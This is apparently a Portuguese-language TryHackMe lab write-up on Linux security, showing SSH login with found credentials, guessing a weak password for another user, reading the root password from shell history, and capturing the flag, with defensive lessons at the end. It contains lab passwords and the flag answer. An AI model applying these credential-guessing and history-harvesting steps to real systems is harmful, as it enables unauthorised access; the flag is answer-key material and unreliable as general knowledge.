# TryHackMe – Segurança do Sistema Operacional

**Data:** 24/12/2026  
**Alvo:** `10.66.133.179` 

## Objetivo
Praticar acesso inicial via SSH, enumeração básica no Linux, exploração de senha fraca e escalação de privilégio para `root`.

## Passo a passo

### 1. Acesso inicial (`sammie`)
Durante uma vistoria na empresa, foi encontrado um papel com as credenciais da usuária `sammie`. Usei elas para entrar via SSH:

    ssh sammie@10.66.133.179

Conferi o usuário e o que tinha no diretório dela:

    sammie@ip-10-66-133-179:~$ whoami
    sammie
    sammie@ip-10-66-133-179:~$ ls
    country.txt  draft.md  icon.png  password.txt  profile.jpg

### 2. Enumeração
Abri o `password.txt` (tinha a própria senha dela salva em texto claro) e fui ver os outros usuários em `/home`:

    sammie@ip-10-66-133-179:~$ cat password.txt
    sammie
    dragon

    sammie@ip-10-66-133-179:~$ cd /home/
    sammie@ip-10-66-133-179:/home$ ls
    johnny  linda  sammie  strategos  ubuntu

Usuários encontrados: `johnny`, `linda`, `sammie`, `strategos` e `ubuntu`.

### 3. Acesso ao usuário `johnny`
Saí da sessão da `sammie` e testei a senha fraca `abc123` no usuário `johnny`:

    ssh johnny@10.66.133.179

Tentei listar e entrar em `/root`, mas deu permissão negada:

    johnny@ip-10-66-133-179:/$ cd root/
    -bash: cd: root/: Permission denied
    johnny@ip-10-66-133-179:/$ ls root/
    ls: cannot open directory 'root/': Permission denied

### 4. Análise do histórico
Sem acesso ao `/root`, fui olhar o histórico de comandos do usuário com `history`:

    johnny@ip-10-66-133-179:/$ history
    ...
        7  su - root
        8  happyHack!NG
        9  su - root
    ...

A senha do root `happyHack!NG` acabou sendo digitada direto no terminal e ficou salva no histórico.

### 5. Escalação para `root` e flag
Com a senha em mãos, rodei `su` para virar `root`. Acabei rodando `cat flag.txt` antes de entrar em `/root`, depois corrigi com `cd root/` e li a flag:

    johnny@ip-10-66-133-179:/$ su
    Password: 
    root@ip-10-66-133-179:/# ls root/
    flag.txt  snap
    root@ip-10-66-133-179:/# cat flag.txt
    cat: flag.txt: No such file or directory
    root@ip-10-66-133-179:/# cd root/
    root@ip-10-66-133-179:~# cat flag.txt
    THM{YouGotRoot}

**Flag:** `THM{YouGotRoot}`

## O que ficou desse lab
- Senha anotada em papel facilita o acesso inicial sem precisar explorar nenhuma falha técnica.
- Senhas fracas como `abc123` ainda derrubam conta fácil.
- Vale sempre checar o `history` durante a enumeração — erro de digitação de senha vira vazamento.
- Como evitar: não deixar senha em papel/arquivo, usar senhas fortes (ou chave SSH).
